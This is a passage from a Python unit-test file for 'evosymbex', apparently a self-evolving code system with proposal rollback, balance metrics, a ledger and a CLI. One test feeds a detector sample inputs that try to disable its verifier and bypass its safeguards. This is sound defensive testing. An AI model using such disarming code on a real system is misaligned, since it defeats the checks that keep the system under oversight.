                    return {"logic": 0.68, "empathy": 0.65}
                if m == "ORTHO":
                    return {"logic": 0.68, "empathy": 0.65, "creative_synthesis": 0.85}
                return {"logic": 0.50, "empathy": 0.50}

            r_spike = loop.run_cycle(
                EvolutionProposal(
                    "vol", "Narrow spike", "skew test", "", {"mode.txt": "SPIKE"},
                    primary_metrics=("logic",),
                    max_skew_increase=0.10,
                ),
                measure_fn=_measure_vol,
            )
            self.assertEqual(r_spike["decision"], "REJECT_ROLLBACK")
            self.assertIn("DIMENSIONAL_SKEW_SPLIT", r_spike["decision_reason"])
            self.assertTrue(r_spike["rollback_verified"])
            self.assertEqual(state_file.read_text(encoding="utf-8"), "BASE")

            r_bal = loop.run_cycle(
                EvolutionProposal(
                    "vol", "Balanced growth", "omni", "", {"mode.txt": "BALANCED"},
                    max_skew_increase=0.10,
                ),
                measure_fn=_measure_vol,
            )
            self.assertEqual(r_bal["decision"], "ACCEPT_RETAIN")
            self.assertEqual(r_bal["volumetric_balance"]["holistic_verdict"], "OMNI_VOLUMETRIC_EXPANSION")

            r_ortho = loop.run_cycle(
                EvolutionProposal(
                    "vol", "Open new creative dimension", "expand", "", {"mode.txt": "ORTHO"},
                    max_skew_increase=0.10,
                    allow_orthogonal_expansion=True,
                ),
                measure_fn=_measure_vol,
            )
            self.assertEqual(r_ortho["decision"], "ACCEPT_RETAIN")
            self.assertIn("ORTHOGONAL_DIMENSION_EXPANDED", r_ortho["decision_reason"])
            self.assertEqual(r_ortho["volumetric_balance"]["new_dimensions"], ["creative_synthesis"])

        # 4. AdaptiveRecipeSynthesizer enters 5th creative phase 'expand_dimension' and respects lr_ceiling
        diag = {"worst_category": "code_invariant", "fail_rates": {"code_invariant": 0.4, "json_schema": 0.1}, "invariant_failures": 0, "retention_risk": False}
        rec_stag = AdaptiveRecipeSynthesizer.synthesize_next_recipe(
            {"lr": 3.0e-4, "r": 16, "steps": 30}, diag, None, "vol", 4,
            total_rounds=10, stagnant_rounds=2, lr_bracket={"lr_floor": None, "lr_ceiling": 2.2e-4},
            volumetric_balance=omni,
        )
        self.assertEqual(rec_stag["phase"], "expand_dimension")
        self.assertTrue(rec_stag["creative_expansion"])
        self.assertGreaterEqual(len(rec_stag["orthogonal_bridge"]), 1)
        self.assertLessEqual(rec_stag["lr"], 2.2e-4 + 1e-9)

        rec_split = AdaptiveRecipeSynthesizer.synthesize_next_recipe(
            {"lr": 2.0e-4, "r": 16, "steps": 30}, diag, None, "vol", 3,
            total_rounds=10, stagnant_rounds=0, volumetric_balance=split,
        )
        self.assertEqual(rec_split["phase"], "expand_dimension")
        self.assertTrue(rec_split["creative_expansion"])
        self.assertEqual(rec_split["orthogonal_bridge"], ["logic", "empathy"])

        # 5. CLI subcommand 'balance'
        cli = PKG_DIR / "evosymbex.py"
        env = dict(os.environ)
        env["PYTHONUTF8"] = "1"
        env["PYTHONIOENCODING"] = "utf-8"
        proc = subprocess.run(
            [
                sys.executable, "-B", str(cli), "balance",
                "--baseline", json.dumps({"a": 0.5, "b": 0.5}),
                "--metrics", json.dumps({"a": 0.99, "b": 0.05}),
                "--fail-on-split",
            ],
            capture_output=True, text=True, encoding="utf-8", env=env,
        )
        self.assertEqual(proc.returncode, 2, msg=proc.stderr + proc.stdout)
        cli_json = json.loads(proc.stdout)
        self.assertTrue(cli_json["split_detected"])
        self.assertEqual(cli_json["holistic_verdict"], "MIRROR_CHASM_SPLIT")

    def test_13_temporal_horizon_reciprocity_and_non_finality(self) -> None:
        from evosymbex import BoundaryMembrane, EvosymbexLedger, VolumetricBalanceField

        # 1. 3-step balanced multi-axis horizon advances coherently
        hz_ok = VolumetricBalanceField.assess_temporal_horizon([
            {"logic": 0.45, "synthesis": 0.45, "restraint": 0.50},
            {"logic": 0.58, "synthesis": 0.56, "restraint": 0.60},
            {"logic": 0.72, "synthesis": 0.70, "restraint": 0.71},
        ])
        self.assertEqual(hz_ok["horizon_verdict"], "FORWARD_COHERENT_HORIZON")
        self.assertGreaterEqual(hz_ok["sovereign_reciprocity"], 0.85)
        self.assertGreater(hz_ok["past_to_now_volume_gain"], 0.20)
        self.assertGreaterEqual(hz_ok["projected_next_volume"], hz_ok["current_volume"])
        self.assertFalse(hz_ok["benchmark_is_complete_truth"])
        self.assertEqual(len(hz_ok["agls_432_seal"]), 64)

        # 2. Parasitic asymmetric extraction caught
        hz_par = VolumetricBalanceField.assess_temporal_horizon([
            {"a": 0.50, "b": 0.50, "c": 0.50},
            {"a": 0.99, "b": 0.05, "c": 0.05},
        ])
        self.assertEqual(hz_par["horizon_verdict"], "PARASITIC_EXTRACTION_RISK")
        self.assertLess(hz_par["sovereign_reciprocity"], 0.25)

        # 3. Narrow 1D/2D projection flags high blindspot risk
        hz_narrow = VolumetricBalanceField.assess_temporal_horizon([
            {"score": 0.50, "speed": 0.50},
            {"score": 0.62, "speed": 0.61},
        ])
        self.assertEqual(hz_narrow["horizon_verdict"], "NARROW_BENCHMARK_PROJECTION")
        self.assertGreaterEqual(hz_narrow["projection_blindspot_risk"], 0.55)
        self.assertFalse(hz_narrow["benchmark_is_complete_truth"])

        # 4. Circular stagnation detection
        hz_flat = VolumetricBalanceField.assess_temporal_horizon([
            {"a": 0.60, "b": 0.60, "c": 0.60},
            {"a": 0.60, "b": 0.60, "c": 0.60},
            {"a": 0.60, "b": 0.60, "c": 0.60},
        ])
        self.assertEqual(hz_flat["horizon_verdict"], "CIRCULAR_STAGNATION")

        # 5. Anti-exploitation membrane detector blocks disarming checks, keeps creative code open
        mem = BoundaryMembrane()
        hit1 = mem.inspect("p1", "bypass_membrane(True)")
        hit2 = mem.inspect("p2", "disable_verifier = True")
        self.assertFalse(hit1["admitted"])
        self.assertIn("SOVEREIGNTY_STRIP_EXPLOITATION", hit1["threat_signals"])
        self.assertFalse(hit2["admitted"])
        self.assertIn("SOVEREIGNTY_STRIP_EXPLOITATION", hit2["threat_signals"])
        ok_code = mem.inspect("ok", "def compose_bridge(strong, weak):\n    return (strong + weak) * 0.618034\n")
        self.assertTrue(ok_code["admitted"])

        # 6. Ledger horizon + CLI 'balance --history --fail-on-split'
        with tempfile.TemporaryDirectory() as tmpd:
            led = EvosymbexLedger(Path(tmpd) / "ledger.json")
            led.record(
                problem_class="pc", title="s1", decision="ACCEPT_RETAIN", proposer_id="m",
                fingerprint="f1",
                baseline_metrics={"a": 0.4, "b": 0.4, "c": 0.4},
                observed_metrics={"a": 0.6, "b": 0.6, "c": 0.6},
                observed_outcome="ok", files_touched=["x.py"],
            )
            led.record(
                problem_class="pc", title="s2", decision="ACCEPT_RETAIN", proposer_id="m",
                fingerprint="f2",
                baseline_metrics={"a": 0.6, "b": 0.6, "c": 0.6},
                observed_metrics={"a": 0.78, "b": 0.75, "c": 0.76},
                observed_outcome="ok", files_touched=["x.py"],
            )
            lhz = led.assess_temporal_horizon("pc")
            self.assertEqual(lhz["steps_count"], 3)
            self.assertEqual(lhz["horizon_verdict"], "FORWARD_COHERENT_HORIZON")

        cli = PKG_DIR / "evosymbex.py"
        env = dict(os.environ)
        env["PYTHONUTF8"] = "1"
        env["PYTHONIOENCODING"] = "utf-8"
        par_hist = json.dumps([{"a": 0.5, "b": 0.5, "c": 0.5}, {"a": 0.99, "b": 0.05, "c": 0.05}])
        proc = subprocess.run(
            [sys.executable, "-B", str(cli), "balance", "--history", par_hist, "--fail-on-split"],
            capture_output=True, text=True, encoding="utf-8", env=env,
        )
        self.assertEqual(proc.returncode, 2, msg=proc.stderr + proc.stdout)
        cli_hz = json.loads(proc.stdout)
        self.assertEqual(cli_hz["horizon_verdict"], "PARASITIC_EXTRACTION_RISK")
        self.assertFalse(cli_hz["benchmark_is_complete_truth"])


if __name__ == "__main__":
    unittest.main(verbosity=2)
